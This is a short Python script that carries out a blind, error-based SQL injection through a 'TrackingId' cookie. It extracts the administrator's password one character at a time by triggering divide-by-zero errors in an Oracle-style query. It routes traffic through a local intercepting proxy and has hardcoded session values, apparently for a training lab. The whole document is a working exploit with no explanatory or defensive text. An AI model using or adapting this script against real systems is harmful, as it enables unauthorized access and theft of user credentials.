import sys
import requests
import urllib3
from urllib.parse import quote
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies = {'http':"http://127.0.0.1:8080",'https':"http://127.0.0.1:8080"}

def sqli_password(url):
    password_extracted =""

    for i in range(1,21):
        for j in range(48,123):     #ascii equivalent from "0" to "z"


            char = chr(j)

            sqli_payload =("' AND (SELECT CASE WHEN SUBSTR(password, %s, 1)='%s'" \
            " THEN TO_CHAR(1/0) ELSE 'a' END FROM users" 
            " where username='administrator') ='a--") % (i, char)


            sqli_payload_encoded =quote(sqli_payload)
            cookie= {'TrackingId' : 'NiX2NDDlEvg0dWJf' + sqli_payload_encoded, 'session': 'U0mw5LwL9v9Thtjfk3ZOqnnP4lY9hMt0' }
            r = requests.get(url,cookies = cookie, verify = False, proxies = proxies)
            
            if "Internal Server Error" in r.text:
                password_extracted += char
                sys.stdout.write('\r' + password_extracted)
                sys.stdout.flush()
                break
    print



def main():
    if len(sys.argv)!=2:
        print(" (+) Usage: python3 script.py <URL>")
        print(" (+) Example: python3 script.py https://example.com")

    url = sys.argv[1]
    print(" (+) Retrieving administrator password")
    sqli_password(url)

if __name__ == "__main__":
    main()

